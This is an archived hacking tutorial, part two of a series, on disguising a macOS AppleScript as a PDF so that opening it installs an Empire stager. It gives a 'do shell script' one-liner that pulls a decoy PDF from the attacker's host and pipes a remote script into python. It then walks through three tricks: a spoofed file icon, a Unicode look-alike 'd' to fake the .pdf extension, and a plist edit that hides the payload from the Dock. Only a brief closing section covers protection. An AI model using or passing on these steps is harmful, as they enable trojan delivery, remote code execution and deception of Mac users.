---
title: "Create a Fake PDF Trojan with AppleScript, Part 2 (Disguising the Script)"
description: "With the macOS stager created and the attacker's system hosting the Empire listener, the malicious AppleScript can be designed and disguised to appear as a..."
pubDate: 2018-05-22
updatedDate: 2020-04-03
cover: ./cover.webp
tags: ["Archive", "Null Byte", "Defense Evasion", "Execution", "Obfuscation", "Trojan", "Phishing", "macOS"]
---

> [!note]
> Authored by [tokyoneon](/about), this post was originally published on [WonderHowTo](https://null-byte.wonderhowto.com/how-to/hacking-macos-create-fake-pdf-trojan-with-applescript-part-2-disguising-script-0184706/) before 2022 and is reproduced here for archival purposes.

With the [macOS stager created](https://null-byte.wonderhowto.com/how-to/hacking-macos-create-fake-pdf-trojan-with-applescript-part-1-creating-stager-0184692/) and the attacker's system hosting the Empire listener, the malicious AppleScript can be designed and disguised to appear as a legitimate PDF using a few Unicode and icon manipulation tricks.

A real PDF is required for the attack to work. Files over 1 MB in size would be too large and may cause the target to become suspicious. The real PDF will be downloaded every time the target opens the Trojanized AppleScript (the fake PDF), so the real PDF should be only one page and small enough to download quickly. Otherwise, the target might start wondering why it takes a few seconds for the PDF to load in Preview when it should be instantaneous.

- **Previously: [Fake PDF Trojan with AppleScript, Part 1 (Creating the Stager)](https://null-byte.wonderhowto.com/how-to/hacking-macos-create-fake-pdf-trojan-with-applescript-part-1-creating-stager-0184692/)**

In this follow-up to the [first part on creating a malicious PDF for MacBooks](https://null-byte.wonderhowto.com/how-to/hacking-macos-create-fake-pdf-trojan-with-applescript-part-1-creating-stager-0184692/), I'll show how to quickly create a PDF using the _cover_ of a CompTIA study guide found on [AllITebooks](https://www.allitebooks.com/?s=comptia), but a higher quality image should be used during a real scenario.

## Copy a PDF Cover Image

In your web browser, navigate to a site that has the PDF that's going to be cloned. In my example, that's the [CompTIA study guide](https://www.allitebooks.com/comptia-security-practice-tests/) on AllITebooks. You don't actually need to download the PDF file, you just need the first image that appears in the preview, so right-click on that, select "Save Image As," then "Save" it with the name **cover.jpg** into the files/ directory.

![Hacking macOS: How to Create a Fake PDF Trojan with AppleScript, Part 2 (Disguising the Script)](./01.webp)

## Install GIMP & Open the Image

In order to manipulate the PDF's cover image, we'll need GIMP, a popular image-manipulation application that's totally free. To install it, use the **[apt-get](https://null-byte.wonderhowto.com/how-to/hack-like-pro-linux-basics-for-aspiring-hacker-part-5-installing-new-software-0147591/)** command below.

```
~# apt-get update && apt-get install gimp

Hit:1 https://packages.microsoft.com/repos/microsoft-debian-stretch-prod stretch InRelease
Hit:2 http://kali.download/kali kali-rolling InRelease
Reading package lists... Done
Reading package lists... Done
Building dependency tree
Reading state information... Done
The following packages were automatically installed and are no longer required:
  dh-python libcodec2-0.8.1 libcrystalhd3 libdouble-conversion1 liblinear3
  libmysofa0 libtasn1-doc libwireshark11 libwiretap8 libwscodecs2 libwsutil9
Use 'apt autoremove' to remove them.
The following additional packages will be installed:
  gimp-data libamd2 libavcodec58 libavfilter7 libavformat58 libavresample4
  libavutil56 libbabl-0.1-0 libcamd2 libccolamd2 libcholmod3 libcodec2-0.9
  libcolamd2 libgegl-0.4-0 libgegl-common libgimp2.0 libheif1 libilmbase24
  libjson-c4 libmetis5 libmypaint-1.5-1 libmypaint-common libmysofa1 libopenexr24
  libpostproc55 libraw19 librubberband2 libsdl2-2.0-0 libsuitesparseconfig5
  libswresample3 libswscale5 libumfpack5 libvpx6 libwebpmux3 libx265-179

...

Setting up gimp (2.10.14-3) ...
Processing triggers for mime-support (3.62) ...
Processing triggers for hicolor-icon-theme (0.17-2) ...
Processing triggers for gnome-menus (3.31.4-3) ...
Processing triggers for libc-bin (2.30-2) ...
Processing triggers for man-db (2.8.5-2) ...
Processing triggers for desktop-file-utils (0.23-4) ...
root@kali:~#
```

Once installed, open cover.jpg in GIMP with the below command.

```
~# gimp cover.jpg
```

## Export the Cover Image as a PDF

Next, export the image to the files/ directory by navigating to "File," then "Export As." Change the file name to **real.pdf** and file type to "Portable Document Format (*.pdf)."

![Screenshot of the export dialog in an image editing software, showing options to save an image in PNG format and select PDF as the file type.](./02.webp)

## Change the Canvas Size

Apple icons _must_ be perfectly symmetrical squares and the cover.jpg is rectangular. To fix this, navigate to the "Image" button in GIMP, then edit the "Canvas Size."

![Hacking macOS: How to Create a Fake PDF Trojan with AppleScript, Part 2 (Disguising the Script)](./03.webp)

Change the _Width_ to match the _Height_, and click "Resize" to save the changes. The new canvas will show a ton of transparent space on the right-side of the image. To center image, use the "Align" tool found in "Tools," then "Transform Tools."

![Image editing software interface displaying options for filters and a study guide document.](./04.webp)

Then, left-click once on image to select it, and click the "Align center" button. Notice the transparent space is even on both sides of the cover photo now, as seen below.

![CompTIA Security+ Study Guide book cover](./05.webp)

## Resize the Image

Now, resize the image by navigating to "Image," then "Scale Image," then change the _Width_ and _Height_ to **256** pixels.

![Scale image settings with dimensions and resolution options.](./06.webp)

## Export the Cover Image in PNG Format

Export the image again to the files/ directory by navigating to "File," then "Export As." Change the file name to **cover.png** and the file type to "PNG image (*.png)."

![Image export settings interface with options to save as file type and create a folder.](./07.webp)

## Convert to ICNS Format

The last step for the images is to convert the cover.png into [Apple's ICNS icon file format](https://en.wikipedia.org/wiki/Apple__Icon__Image__format). This can be done by uploading the cover.png to [cloudconvert](https://cloudconvert.com/png-to-icns) and clicking the "Start Conversion" button.

!["Online tool for converting PNG images to ICNS format."](./08.webp)

When the conversion is finished, download and save the .icns file to the files/ directory. There should now be four files in the files/ directory (you can check with **[ls](https://null-byte.wonderhowto.com/how-to/hack-like-pro-linux-basics-for-aspiring-hacker-part-2-creating-directories-files-0147234/)**).

```
~# cd files
~/files# ls

cover.icns  cover.jpg   cover.png   real.pdf
```

The **cover.jpg** and **cover.png** were used as templates and are no longer required. The **real.pdf** is a small PDF that will be downloaded by the target every time the AppleScript (the fake PDF) is opened. The **cover.icns** is the Apple icon file which will be used in a later step.

That's it for the Kali Linux end of things. To create the malicious AppleScript (fake PDF), I'll be using [Script Editor](https://en.wikipedia.org/wiki/AppleScript_Editor) in macOS High Sierra.

## Create the AppleScript

It should be possible to create trojanized AppleScripts using Kali, but it's a bit more involved than this article allows for. To keep things simple, I'll use macOS with AppleScript version 2.7 and Script Editor version 2.10. If readers would like a full Kali Linux method, please leave a comment below, and I'll see what I can do.

To start, copy the real PDF that's going to be cloned to the macOS desktop. This will allow the attacker to see a side-by-side comparison while creating the fake PDF.

![Hacking macOS: How to Create a Fake PDF Trojan with AppleScript, Part 2 (Disguising the Script)](./09.webp)

Then, search for and open Apple's built-in Script Editor from Spotlight, Launchpad, or the "Utilities" folder in "Applications," then copy the below script into the window. This is the one-liner AppleScript that will be executed on the victim's MacBook when the fake PDF is double-clicked.

```
do shell script "s=ATTACKER-IP-ADDRESS:PORT; curl -s $s/real.pdf | open -f -a Preview.app & curl -s $s/script | python -"
```

- The start of the script (**do shell script**) is the AppleScript that instructs the MacBook to run the following code.
- The attacker's server is set as a variable (**s=_ATTACKER-IP-ADDRESS:PORT_**), and should be changed to the attacker's local IP address. For example, **s=192.16.0.14:8080**.
- The real PDF is downloaded (**curl -s $s/real.pdf**) from the attacker's server, piped (**|**) and opened (**open -f -a Preview.app**) using the macOS Preview application.
- Last, the Empire stager, saved as "script" on the attacker's server, is downloaded (**& curl -s $s/script | python -**) and executed using Python on the victim's MacBook.

Next, click on "File" in the menu bar, then "Export," to begin saving the AppleScript.

![Screenshot of a software menu with the "Export" option highlighted.](./10.webp)

Export to the desktop using the file name **fake**, change the _File Format_ to "Application," and uncheck "Show startup screen."

![Hacking macOS: How to Create a Fake PDF Trojan with AppleScript, Part 2 (Disguising the Script)](./11.webp)

Functionally speaking, the fake PDF behaves as intended. But looking at the two files side by side now, there's still a lot of work to be done to make it appear like the real PDF on the left.

![](/img/archive/hacking-macos-create-fake-pdf-trojan-with-applescript-part-2-disguising-script/12.gif)

## Change the Icon

As seen in GIF above, for the real.pdf, macOS will generally use the first page of the PDF to generate the file icon. This, of course, can be easily spoofed using the .icns created earlier. To change the icon, move the cover.icns file from the Kali system to the MacBook, right-click on the **fake** file, then select "Get Info."

![Context menu in macOS showing options for a file, with "Get Info" highlighted.](./13.webp)

Next, drag and drop the cover.icns file into fake's _Info_ window to change the icon.

![](/img/archive/hacking-macos-create-fake-pdf-trojan-with-applescript-part-2-disguising-script/14.gif)

The AppleScript is starting to look more like the real PDF. With a little patience, the fold in the top-right corner of the icon, shadowing around the icon, and binder rings can be easily spoofed using GIMP and other photo editor tricks. The details of further spoofing the cover photo are a bit tedious so I'll move on â you get the idea.

![Two spiral-bound books titled "History" and "Date" against a gradient background.](./15.webp)

## Spoof the File Extension with Unicode

The bigger issue is the file name. Ideally, an AppleScript with a PDF file extension is desired. But changing the file extension to .pdf causes macOS to show the AppleScripts _true_ file extension.

![](/img/archive/hacking-macos-create-fake-pdf-trojan-with-applescript-part-2-disguising-script/16.gif)

As seen above, macOS automatically appends the .app extension. One way to get a convincing file extension is to use [Unicode](https://en.wikipedia.org/wiki/Unicode), a character encoding standard, which provides a [unique number for every character](https://en.wikipedia.org/wiki/List_of_Unicode_characters).

Unicode "U+1E0B" is the Latin small letter D with a dot above it and, at a glance, appears exactly like a normal "d" character.

![Latin Extended Additional character chart with codes and descriptions.](./17.webp)

Copying this character from the [Wikipedia page](https://en.wikipedia.org/wiki/List_of_Unicode_characters) and pasting it into the AppleScript file name creates a much more convincing file extension.

![](/img/archive/hacking-macos-create-fake-pdf-trojan-with-applescript-part-2-disguising-script/18.gif)

At a glance, this difference could easily be mistaken for a spec of dust. Upon much closer inspection, the difference in the Latin "d" is more obvious.

![Hacking macOS: How to Create a Fake PDF Trojan with AppleScript, Part 2 (Disguising the Script)](./19.webp)

This is just one of the many available Unicode characters which can be used for such extension spoofing attacks and [other types of attacks](https://null-byte.wonderhowto.com/news/impossible-identify-website-phishing-attack-leaves-chrome-firefox-users-vulnerable-but-you-can-prevent-0177172/).

## Hide the Python Script from the Dock

Another issue I found with using AppleScripts in this way, the Dock shows two new items after the script has been executed.

![Hacking macOS: How to Create a Fake PDF Trojan with AppleScript, Part 2 (Disguising the Script)](./20.webp)

One icon represents Preview displaying the real PDF, the other icon represents the malicious Python script which executed in the background. To resolve this, right-click on the fake.pdf file, then "Show Package Contents."

![Two spiral-bound notebooks displayed on a computer screen with a file menu open.](./21.webp)

Navigate to the "Contents" directory, and open the "Info.plist" file in TextEdit. Add the following [NSUIElement](https://apple.stackexchange.com/questions/92004/is-there-a-way-to-hide-certain-apps-from-the-cmdtab-menu) text to the Info.plist file.

```
<key>NSUIElement</key>
<string>1</string>
```

This is what it should look like in TextEdit:

![Hacking macOS: How to Create a Fake PDF Trojan with AppleScript, Part 2 (Disguising the Script)](./22.webp)

Opening the fake PDF will no longer spawn two icons in the macOS dock.

![](/img/archive/hacking-macos-create-fake-pdf-trojan-with-applescript-part-2-disguising-script/23.gif)

## How to Protect Against AppleScript Attacks

If you want to make sure you don't fall victim to opening a malicious PDF like this one on your MacBook or other Mac computer, there are a few obvious things you can do to make these AppleScript payloads more noticeable.

- **Don't double-click files**. It's always best to explicitly choose which program to use when opening files. Right-click on the desired file, and manually choose an application from the "Open With" menu.
- **Show all filename extensions**. This Unicode trick was tested against High Sierra with the default Finder settings where "Show all filename extensions" was disabled by default. To enable this setting, navigate to "Finder" in the menu bar, then "Preferences," and check the option under the "Advanced" tab.

![Folder preferences window showing options for displaying file extensions on a Mac.](./24.webp)

There's more to come in my hacking macOS series. In upcoming articles, I'll explore vectors for delivering the fake.pdf files to unsuspecting macOS users, post-exploitation keyloggers, Keychain password dumping, taking screenshots through the webcam, and much more. My [epic quest to debunk the myth](https://null-byte.wonderhowto.com/collection/hacking-mac-osx-macos/) that _macOS is more secure than Windows 10_ isn't over yet.


> [!note]
> Authored by [tokyoneon](/about), this post was originally published on [WonderHowTo](https://null-byte.wonderhowto.com/how-to/hacking-macos-create-fake-pdf-trojan-with-applescript-part-2-disguising-script-0184706/) before 2022 and is reproduced here for archival purposes.